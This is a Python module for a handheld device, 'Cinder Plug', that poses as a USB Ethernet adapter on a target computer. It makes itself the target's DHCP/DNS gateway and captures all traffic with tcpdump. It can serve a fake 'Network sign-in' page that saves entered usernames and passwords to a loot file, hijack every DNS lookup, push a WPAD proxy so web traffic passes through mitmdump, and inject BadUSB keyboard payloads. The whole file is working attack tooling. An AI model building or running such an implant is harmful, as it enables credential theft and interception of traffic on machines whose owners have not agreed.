"""Cinder Plug: USB Ethernet implant over the USB-C device port.

The CardputerZero exposes a USB Ethernet function (ECM for Linux/macOS,
RNDIS for Windows), becomes the target's DHCP/DNS gateway, and can capture
traffic, share its own internet connection, or serve a local sign-in page.

Nothing starts without an explicit confirm click.  Every process, address
and forwarding rule is removed by :func:`stop`, which is also called from the
panic stop.  The target sees only the USB device it was plugged into.
"""

from __future__ import annotations

import csv
import datetime as dt
import json
import re
import tempfile
import os
import subprocess
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

from ..config import Paths
from .capability import tool
from . import badusb

GADGET_DIR = Path("/sys/kernel/config/usb_gadget/cinder_plug")
UDC_DIR = Path("/sys/class/udc")
ADDR = "10.55.0.1"
PREFIX = "24"
PORT = 80
MODES = {"ecm": "ECM (Linux/macOS)", "rndis": "RNDIS (Windows)"}
STATE_LOCK = threading.Lock()
SESSION: dict[str, object] = {}
_IFACE_RE = re.compile(r"^[A-Za-z0-9_.:-]{1,32}$")


def _state_file(paths: Paths | None) -> Path:
    root = (paths.data if paths is not None else Path("/var/lib/cinder")) / "plug"
    return root / "state.json"


def _save_state(paths: Paths) -> None:
    target = _state_file(paths)
    tmp = None
    try:
        target.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
        fd, tmp = tempfile.mkstemp(
            prefix=".state-", suffix=".tmp", dir=str(target.parent))
        with os.fdopen(fd, "w", encoding="utf-8") as handle:
            handle.write(json.dumps({
                "iface": str(SESSION.get("iface") or ""),
                "wan": str(SESSION.get("wan") or ""),
                "ip_forward": str(SESSION.get("ip_forward") or ""),
            }) + "\n")
        try:
            os.chmod(tmp, 0o600)
        except OSError:
            pass
        os.replace(tmp, target)
        tmp = None
    except OSError:
        pass
    finally:
        if tmp is not None:
            try:
                os.unlink(tmp)
            except OSError:
                pass


def _clear_state(paths: Paths | None) -> None:
    try:
        _state_file(paths).unlink(missing_ok=True)
    except OSError:
        pass


def _run(argv: list[str], timeout: float = 10) -> tuple[int, str]:
    try:
        proc = subprocess.run(argv, capture_output=True, text=True,
                              timeout=timeout, errors="replace", check=False)
        return proc.returncode, (proc.stdout + proc.stderr).strip()
    except (OSError, subprocess.TimeoutExpired) as exc:
        return 126, str(exc)


def _write(path: Path, value: str) -> None:
    path.write_text(value, encoding="ascii")


def _udc() -> str:
    try:
        return sorted(UDC_DIR.iterdir())[0].name
    except (OSError, IndexError):
        return ""


def _net_ifaces() -> list[str]:
    rows = []
    try:
        for path in sorted(Path("/sys/class/net").glob("usb*")):
            rows.append(path.name)
    except OSError:
        pass
    return rows


def interface() -> str:
    rows = _net_ifaces()
    return rows[0] if rows else ""


def active() -> bool:
    if GADGET_DIR.is_dir():
        try:
            return bool((GADGET_DIR / "UDC").read_text(encoding="ascii").strip())
        except OSError:
            return False
    return False


def capability() -> tuple[str, str]:
    """Return (status, detail) without changing hardware."""
    if os.geteuid() != 0:
        return "unavailable", "Cinder Plug needs root (run CINDER as the service)"
    if not Path("/sys/kernel/config").is_dir():
        return "unavailable", "configfs is not mounted at /sys/kernel/config"
    if not _udc():
        return "unavailable", "no USB device controller (check the HOST/DEVICE switch)"
    if tool("modprobe") is None:
        return "unavailable", "modprobe is missing"
    if tool("dnsmasq") is None:
        return "unavailable", "dnsmasq is missing"
    detail = "ECM/RNDIS USB Ethernet, DHCP/DNS"
    if tool("tcpdump") is None:
        detail += " (tcpdump missing: capture disabled)"
    return "ready", detail


def short_status() -> str:
    if active():
        return "implant up"
    status, _detail = capability()
    return "ready" if status == "ready" else "unavailable"


def _teardown_gadget() -> None:
    if not GADGET_DIR.exists():
        return
    try:
        _write(GADGET_DIR / "UDC", "")
    except OSError:
        pass
    config = GADGET_DIR / "configs" / "c.1"
    if config.is_dir():
        for link in config.iterdir():
            if link.is_symlink():
                try:
                    link.unlink()
                except OSError:
                    pass
    for directory in (
        config / "strings" / "0x409",
        config,
        GADGET_DIR / "strings" / "0x409",
    ):
        try:
            directory.rmdir()
        except OSError:
            pass
    functions = GADGET_DIR / "functions"
    if functions.is_dir():
        for directory in functions.iterdir():
            try:
                directory.rmdir()
            except OSError:
                pass
    try:
        GADGET_DIR.rmdir()
    except OSError:
        pass


def _wait_interface(timeout: float = 8.0) -> str:
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        name = interface()
        if name:
            return name
        time.sleep(0.2)
    return ""


def _wait_hid(timeout: float = 5.0) -> bool:
    end = time.monotonic() + timeout
    while time.monotonic() < end:
        if Path("/dev/hidg0").exists():
            return True
        time.sleep(0.1)
    return False


def _setup_gadget(mode: str, hid: bool = False) -> str:
    func_name = "ecm" if mode == "ecm" else "rndis"
    module = f"usb_f_{func_name}"
    rc, text = _run(["modprobe", "libcomposite"])
    if rc != 0:
        raise RuntimeError(f"libcomposite: {text}")
    rc, text = _run(["modprobe", module])
    if rc != 0:
        raise RuntimeError(f"{module}: {text}")
    if hid:
        rc, text = _run(["modprobe", "usb_f_hid"])
        if rc != 0:
            raise RuntimeError(f"usb_f_hid: {text}")
    _teardown_gadget()
    GADGET_DIR.mkdir(parents=True, exist_ok=True)
    for directory in (
        GADGET_DIR / "strings" / "0x409",
        GADGET_DIR / "configs" / "c.1" / "strings" / "0x409",
        GADGET_DIR / "functions" / f"{func_name}.usb0",
        *([GADGET_DIR / "functions" / "hid.usb0"] if hid else []),
    ):
        directory.mkdir(parents=True, exist_ok=True)
    _write(GADGET_DIR / "idVendor", "0x1d6b")
    _write(GADGET_DIR / "idProduct", "0x0104")
    _write(GADGET_DIR / "bcdDevice", "0x0100")
    _write(GADGET_DIR / "bcdUSB", "0x0200")
    _write(GADGET_DIR / "strings" / "0x409" / "serialnumber", "CINDER-PLUG")
    _write(GADGET_DIR / "strings" / "0x409" / "manufacturer", "CINDER")
    _write(GADGET_DIR / "strings" / "0x409" / "product", "CINDER USB Ethernet")
    _write(GADGET_DIR / "configs" / "c.1" / "strings" / "0x409" / "configuration",
           "CINDER Plug")
    _write(GADGET_DIR / "configs" / "c.1" / "MaxPower", "250")
    func = GADGET_DIR / "functions" / f"{func_name}.usb0"
    link = GADGET_DIR / "configs" / "c.1" / f"{func_name}.usb0"
    if not link.exists():
        os.symlink(func, link)
    if hid:
        hid_func = GADGET_DIR / "functions" / "hid.usb0"
        _write(hid_func / "protocol", "1")
        _write(hid_func / "subclass", "1")
        _write(hid_func / "report_length", "8")
        (hid_func / "report_desc").write_bytes(badusb.REPORT_DESC)
        hid_link = GADGET_DIR / "configs" / "c.1" / "hid.usb0"
        if not hid_link.exists():
            os.symlink(hid_func, hid_link)
    udc = _udc()
    if not udc:
        _teardown_gadget()
        raise RuntimeError(
            "no USB device controller; move the left switch up/top "
            "(DEVICE/SLAVE) and use the right USB-C port")
    try:
        _write(GADGET_DIR / "UDC", udc)
    except OSError as exc:
        _teardown_gadget()
        raise RuntimeError(
            "could not bind the USB controller; move the switch to "
            "DEVICE/SLAVE and use a data cable") from exc
    name = _wait_interface()
    if not name:
        _teardown_gadget()
        raise RuntimeError("USB Ethernet appeared but no usb* interface was found")
    return name


def _default_route_iface() -> str:
    rc, out = _run(["ip", "route", "show", "default"], timeout=4)
    if rc != 0:
        return ""
    for line in out.splitlines():
        parts = line.split()
        if "dev" in parts:
            index = parts.index("dev")
            if index + 1 < len(parts):
                return parts[index + 1]
    return ""


def _dnsmasq_conf(paths: Paths, iface: str, portal: bool,
                  proxy: bool = False) -> Path:
    root = paths.data / "plug"
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    try:
        os.chmod(root, 0o700)
    except OSError:
        pass
    conf = root / "dnsmasq.conf"
    lines = [
        "bind-interfaces",
        f"interface={iface}",
        f"listen-address={ADDR}",
        "dhcp-range=10.55.0.10,10.55.0.50,12h",
        f"dhcp-option=3,{ADDR}",
        f"dhcp-option=6,{ADDR}",
        f"dhcp-leasefile={root / 'dnsmasq.leases'}",
        f"pid-file={root / 'dnsmasq.pid'}",
        f"log-facility={root / 'dnsmasq.log'}",
        "no-resolv",
        "server=1.1.1.1",
        "server=9.9.9.9",
    ]
    if portal:
        lines.append(f"address=/#/{ADDR}")
    if proxy:
        lines.append(f"address=/wpad/{ADDR}")
        lines.append(f'dhcp-option=252,"http://{ADDR}/wpad.dat"')
    conf.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return conf


_WPAD_PAC = f"""function FindProxyForURL(url, host) {{
  return "PROXY {ADDR}:8080; DIRECT";
}}
"""

_PORTAL_PAGE = """<!doctype html>
<html><head><meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>Network sign-in</title>
<style>body{margin:0;background:#0b0d10;color:#e8edf0;font:16px system-ui,sans-serif}
main{max-width:420px;margin:10vh auto;padding:28px;background:#151a20;border:1px solid #2b343d}
h1{font-size:22px;margin:0 0 6px}p{color:#9aa7b0}label{display:block;margin:14px 0 6px;color:#c9d1d9}
input{width:100%;box-sizing:border-box;padding:12px;background:#0b0d10;border:1px solid #39434d;color:#e8edf0}
button{margin-top:18px;width:100%;padding:12px;background:#ff2b3f;border:0;color:#120305;font-weight:700}
</style></head><body><main>
<h1>Network sign-in</h1>
<p>This connection requires a sign-in before access is enabled.</p>
<form method="post" action="/login">
<label>Email or username</label><input name="username" autocomplete="username">
<label>Password</label><input name="password" type="password" autocomplete="current-password">
<button type="submit">Continue</button>
</form></main></body></html>"""


class _PortalHandler(BaseHTTPRequestHandler):
    server_version = "CinderPlug/1.0"

    def _send(self, code: int, body: bytes, kind: str = "text/html; charset=utf-8") -> None:
        self.send_response(code)
        self.send_header("Content-Type", kind)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):  # noqa: N802
        if self.path.split("?", 1)[0] in ("/wpad.dat", "/wpad.da", "/proxy.pac"):
            self._send(200, _WPAD_PAC.encode(),
                       "application/x-ns-proxy-autoconfig")
            return
        self._send(200, _PORTAL_PAGE.encode())

    def do_POST(self):  # noqa: N802
        try:
            length = max(0, min(4096, int(self.headers.get("Content-Length") or 0)))
        except (TypeError, ValueError):
            length = 0
        raw = self.rfile.read(length).decode("utf-8", "replace")
        form = urllib.parse.parse_qs(raw, keep_blank_values=True)
        username = (form.get("username") or [""])[0]
        password = (form.get("password") or [""])[0]
        root = SESSION.get("paths")
        if isinstance(root, Paths):
            loot = root.data / "loot" / "plug"
            loot.mkdir(parents=True, exist_ok=True, mode=0o700)
            try:
                os.chmod(loot, 0o700)
            except OSError:
                pass
            stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
            target = loot / f"portal-{stamp}.csv"
            try:
                with open(target, "a", encoding="utf-8", newline="") as handle:
                    writer = csv.writer(handle)
                    writer.writerow([dt.datetime.now().isoformat(),
                                     username, password])
                os.chmod(target, 0o600)
            except OSError:
                pass
        self._send(200, b"<html><body><h1>Connected</h1>"
                        b"<p>You can close this window.</p></body></html>")


def _start_portal(paths: Paths) -> ThreadingHTTPServer:
    server = ThreadingHTTPServer((ADDR, PORT), _PortalHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True,
                              name="cinder-plug-portal")
    thread.start()
    return server


def _start_proxy(paths: Paths) -> subprocess.Popen | None:
    if tool("mitmdump") is None:
        return None
    root = paths.data / "loot" / "plug"
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    try:
        os.chmod(root, 0o700)
    except OSError:
        pass
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    flows = root / f"proxy-{stamp}.mitm"
    try:
        proc = subprocess.Popen(
            ["mitmdump", "-q", "-p", "8080",
             "--set", f"save_stream_file={flows}"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
    except OSError:
        return None
    try:
        pid = getattr(proc, "pid", None)
        if pid:
            (root / "proxy.pid").write_text(str(pid) + "\n", encoding="ascii")
    except OSError:
        pass
    SESSION["proxy_pid"] = proc
    SESSION["proxy_flows"] = flows
    return proc


def _start_capture(paths: Paths, iface: str) -> subprocess.Popen | None:
    if tool("tcpdump") is None:
        return None
    root = paths.data / "loot" / "plug"
    root.mkdir(parents=True, exist_ok=True, mode=0o700)
    stamp = dt.datetime.now().strftime("%Y%m%d-%H%M%S")
    pcap = root / f"plug-{stamp}.pcap"
    try:
        Path(pcap).touch(mode=0o600, exist_ok=True)
        os.chmod(pcap, 0o600)
    except OSError:
        pass
    try:
        proc = subprocess.Popen(
            ["tcpdump", "-i", iface, "-n", "-s", "0", "-U", "-w", str(pcap)],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            start_new_session=True,
        )
    except OSError:
        return None
    SESSION["pcap"] = pcap
    return proc


def _enable_nat(iface: str) -> str:
    wan = _default_route_iface()
    if not wan:
        return "no default route; NAT not enabled"
    if tool("iptables") is None:
        return "iptables is missing; NAT not enabled"
    try:
        SESSION["ip_forward"] = Path("/proc/sys/net/ipv4/ip_forward").read_text(
            encoding="ascii").strip()
    except OSError:
        SESSION["ip_forward"] = ""
    rc, text = _run(["sysctl", "-w", "net.ipv4.ip_forward=1"], timeout=5)
    if rc != 0:
        return f"ip_forward failed: {text[:80]}"
    commands = [
        ["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", wan,
         "-j", "MASQUERADE"],
        ["iptables", "-A", "FORWARD", "-i", iface, "-o", wan,
         "-j", "ACCEPT"],
        ["iptables", "-A", "FORWARD", "-i", wan, "-o", iface,
         "-m", "state", "--state", "ESTABLISHED,RELATED", "-j", "ACCEPT"],
    ]
    # Record state first so a mid-way failure can remove the rules already
    # added by _disable_nat().
    SESSION["nat"] = {"iface": iface, "wan": wan}
    for argv in commands:
        rc, text = _run(argv, timeout=5)
        if rc != 0:
            _disable_nat()
            return f"iptables failed: {text[:80]}"
    return f"NAT via {wan}"


def _disable_nat() -> None:
    state = SESSION.get("nat")
    if isinstance(state, dict):
        iface = str(state.get("iface") or "")
        wan = str(state.get("wan") or "")
        if iface and wan:
            _run(["iptables", "-D", "FORWARD", "-i", iface, "-o", wan,
                  "-j", "ACCEPT"], timeout=5)
            _run(["iptables", "-D", "FORWARD", "-i", wan, "-o", iface,
                  "-m", "state", "--state", "ESTABLISHED,RELATED", "-j", "ACCEPT"],
                 timeout=5)
            _run(["iptables", "-t", "nat", "-D", "POSTROUTING", "-o", wan,
                  "-j", "MASQUERADE"], timeout=5)
    if SESSION.get("ip_forward") == "0":
        _run(["sysctl", "-w", "net.ipv4.ip_forward=0"], timeout=5)
    SESSION.pop("nat", None)
    SESSION.pop("ip_forward", None)


def start(paths: Paths, mode: str = "ecm", portal: bool = False,
          nat: bool = False, proxy: bool = False, hid: bool = False,
          script: Path | None = None, job=None) -> str:
    """Start the USB Ethernet implant.  Caller must confirm first."""
    mode = mode if mode in MODES else "ecm"
    with STATE_LOCK:
        if active():
            raise RuntimeError("Cinder Plug is already active")
        status, detail = capability()
        if status != "ready":
            raise RuntimeError(detail)
        SESSION.clear()
        SESSION["paths"] = paths
        SESSION["mode"] = mode
        if job:
            job.log(f"# Cinder Plug mode={mode} portal={portal} nat={nat} "
                    f"proxy={proxy} hid={hid}")
        if hid and job:
            job.log("# composite USB Ethernet + HID keyboard")
        try:
            iface = _setup_gadget(mode, hid=hid)
        except Exception:
            SESSION.clear()
            raise
        SESSION["iface"] = iface
        SESSION["hid"] = hid
        _save_state(paths)
        if job:
            job.log(f"+ USB Ethernet {iface}")
        rc, text = _run(["ip", "addr", "replace", f"{ADDR}/{PREFIX}", "dev", iface])
        if rc != 0:
            _stop_locked()
            raise RuntimeError(f"ip addr: {text}")
        _run(["ip", "link", "set", iface, "up"])
        conf = _dnsmasq_conf(paths, iface, portal, proxy=proxy)
        try:
            dnsmasq = subprocess.Popen(
                ["dnsmasq", "--keep-in-foreground", f"--conf-file={conf}"],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
        except OSError as exc:
            _stop_locked()
            raise RuntimeError(f"dnsmasq: {exc}") from exc
        SESSION["dnsmasq"] = dnsmasq
        if job:
            job.log(f"+ DHCP/DNS on {ADDR}/{PREFIX}")
        if portal or proxy:
            try:
                SESSION["portal"] = _start_portal(paths)
            except OSError as exc:
                SESSION["portal_error"] = str(exc)
                if job:
                    job.log(f"!portal: {exc}")
            else:
                if job:
                    job.log(f"+ web http://{ADDR}/")
        if proxy:
            proc = _start_proxy(paths)
            if proc is None:
                SESSION["proxy_error"] = "mitmdump is missing"
                if job:
                    job.log("!mitmdump is missing; WPAD proxy not started")
            elif job:
                job.log(f"+ WPAD proxy port 8080 -> {SESSION.get('proxy_flows')}")
        capture = _start_capture(paths, iface)
        if capture is not None:
            SESSION["tcpdump"] = capture
            if job:
                job.log(f"+ capture {SESSION.get('pcap')}")
        if nat:
            detail = _enable_nat(iface)
            SESSION["nat_detail"] = detail
            _save_state(paths)
            if job:
                job.log(("+ " if "NAT via" in detail else "!") + detail)
        if hid and script is not None:
            if job:
                job.log(f"# HID payload {script.name}")
            try:
                if not _wait_hid():
                    raise RuntimeError("HID device did not appear")
                code = badusb.run_script(script, paths, job)
                SESSION["hid_code"] = code
                if job:
                    job.log(("+ " if code == 0 else "!") + f"HID payload result {code}")
            except Exception as exc:
                SESSION["hid_error"] = str(exc)
                if job:
                    job.log(f"!HID payload: {exc}")
    return iface


def _stop_locked(job=None) -> None:
    for key in ("tcpdump", "dnsmasq", "proxy_pid"):
        proc = SESSION.get(key)
        if proc is not None:
            try:
                proc.terminate()
                proc.wait(timeout=4)
            except (OSError, subprocess.TimeoutExpired):
                try:
                    proc.kill()
                    proc.wait(timeout=2)
                except (OSError, subprocess.TimeoutExpired):
                    pass
    paths = SESSION.get("paths")
    if isinstance(paths, Paths):
        try:
            (paths.data / "loot" / "plug" / "proxy.pid").unlink(missing_ok=True)
        except OSError:
            pass
    server = SESSION.get("portal")
    if server is not None:
        try:
            server.shutdown()
            server.server_close()
        except OSError:
            pass
    _disable_nat()
    iface = str(SESSION.get("iface") or "")
    if iface:
        _run(["ip", "addr", "del", f"{ADDR}/{PREFIX}", "dev", iface], timeout=5)
    _teardown_gadget()
    paths_arg = SESSION.get("paths")
    _clear_state(paths_arg if isinstance(paths_arg, Paths) else None)
    SESSION.clear()
    if job:
        job.log("+ Cinder Plug stopped")


def stop(job=None) -> None:
    """Stop every Plug process and restore host network state."""
    with STATE_LOCK:
        _stop_locked(job)


def status(paths: Paths) -> dict[str, object]:
    iface = str(SESSION.get("iface") or interface())
    pcap = SESSION.get("pcap")
    pcap_path = pcap if isinstance(pcap, Path) else None
    leases = _leases(paths, iface)
    ip = ""
    if iface:
        rc, out = _run(["ip", "-4", "-o", "addr", "show", "dev", iface], timeout=4)
        if rc == 0 and "inet " in out:
            ip = out.split("inet ", 1)[1].split()[0]
    return {
        "active": active(),
        "iface": iface,
        "ip": ip,
        "mode": str(SESSION.get("mode") or ""),
        "hid": bool(SESSION.get("hid")),
        "hid_code": SESSION.get("hid_code"),
        "hid_error": str(SESSION.get("hid_error") or ""),
        "portal": "portal" in SESSION,
        "proxy": SESSION.get("proxy_pid") is not None,
        "proxy_flows": SESSION.get("proxy_flows"),
        "proxy_error": str(SESSION.get("proxy_error") or ""),
        "portal_error": str(SESSION.get("portal_error") or ""),
        "nat": str(SESSION.get("nat_detail") or ""),
        "leases": leases,
        "pcap": pcap_path,
        "pcap_size": pcap_path.stat().st_size if pcap_path and pcap_path.is_file() else 0,
    }


def _leases(paths: Paths, iface: str) -> list[str]:
    rows: list[str] = []
    lease = paths.data / "plug" / "dnsmasq.leases"
    try:
        for line in lease.read_text(encoding="utf-8", errors="replace").splitlines():
            parts = line.split()
            if len(parts) >= 4:
                rows.append(f"{parts[2]}  {parts[3]}  {parts[1]}")
    except OSError:
        pass
    if not rows and iface:
        rc, out = _run(["ip", "neigh", "show", "dev", iface], timeout=4)
        if rc == 0:
            rows = [line.strip() for line in out.splitlines() if line.strip()]
    return rows


def stop_from_panic(paths: Paths | None = None) -> None:
    try:
        if active() or SESSION:
            stop()
        else:
            recover(paths)
    except Exception:
        pass


def _pid_matches(pid: int, token: str) -> bool:
    if pid <= 1 or pid == os.getpid():
        return False
    try:
        cmd = Path(f"/proc/{pid}/cmdline").read_bytes().replace(
            b"\0", b" ").decode("utf-8", "replace").lower()
    except OSError:
        return False
    return token in cmd


def recover(paths: Paths | None = None) -> None:
    """Best-effort cleanup after a crash, without the in-process handles."""
    root = (paths.data if paths is not None else Path("/var/lib/cinder")) / "plug"
    state_file = _state_file(paths)
    saved: dict = {}
    try:
        raw = json.loads(state_file.read_text(encoding="utf-8"))
        if isinstance(raw, dict):
            saved = raw
    except (OSError, ValueError):
        saved = {}
    for name, token in (("dnsmasq.pid", "dnsmasq"), ("proxy.pid", "mitmdump")):
        pid_file = root / name
        try:
            pid = int(pid_file.read_text(encoding="ascii").strip())
            if _pid_matches(pid, token) and (
                    token != "dnsmasq" or "plug" in Path(
                        f"/proc/{pid}/cmdline").read_bytes().decode(
                            "utf-8", "replace")):
                os.kill(pid, 15)
            pid_file.unlink(missing_ok=True)
        except (OSError, ValueError):
            pass
    _run(["pkill", "-f", "mitmdump .*loot/plug/proxy-"], timeout=4)
    _run(["pkill", "-f", "tcpdump -i usb"], timeout=4)
    ifaces = _net_ifaces()
    saved_iface = str(saved.get("iface") or "")
    if _IFACE_RE.match(saved_iface) and saved_iface not in ifaces:
        ifaces = [saved_iface] + ifaces
    for iface in ifaces:
        if _IFACE_RE.match(iface):
            _run(["ip", "addr", "del", f"{ADDR}/{PREFIX}", "dev", iface], timeout=4)
    _teardown_gadget()
    saved_wan = str(saved.get("wan") or "")
    wan = saved_wan if _IFACE_RE.match(saved_wan) else _default_route_iface()
    if wan and _IFACE_RE.match(wan):
        for iface in ifaces or ["usb0"]:
            if not _IFACE_RE.match(iface):
                continue
            _run(["iptables", "-D", "FORWARD", "-i", iface, "-o", wan,
                  "-j", "ACCEPT"], timeout=4)
            _run(["iptables", "-D", "FORWARD", "-i", wan, "-o", iface,
                  "-m", "state", "--state", "ESTABLISHED,RELATED", "-j", "ACCEPT"],
                 timeout=4)
        _run(["iptables", "-t", "nat", "-D", "POSTROUTING", "-o", wan,
              "-j", "MASQUERADE"], timeout=4)
    previous = str(saved.get("ip_forward") or "")
    if previous in ("0", "1"):
        _run(["sysctl", "-w", f"net.ipv4.ip_forward={previous}"], timeout=5)
    try:
        state_file.unlink(missing_ok=True)
    except OSError:
        pass
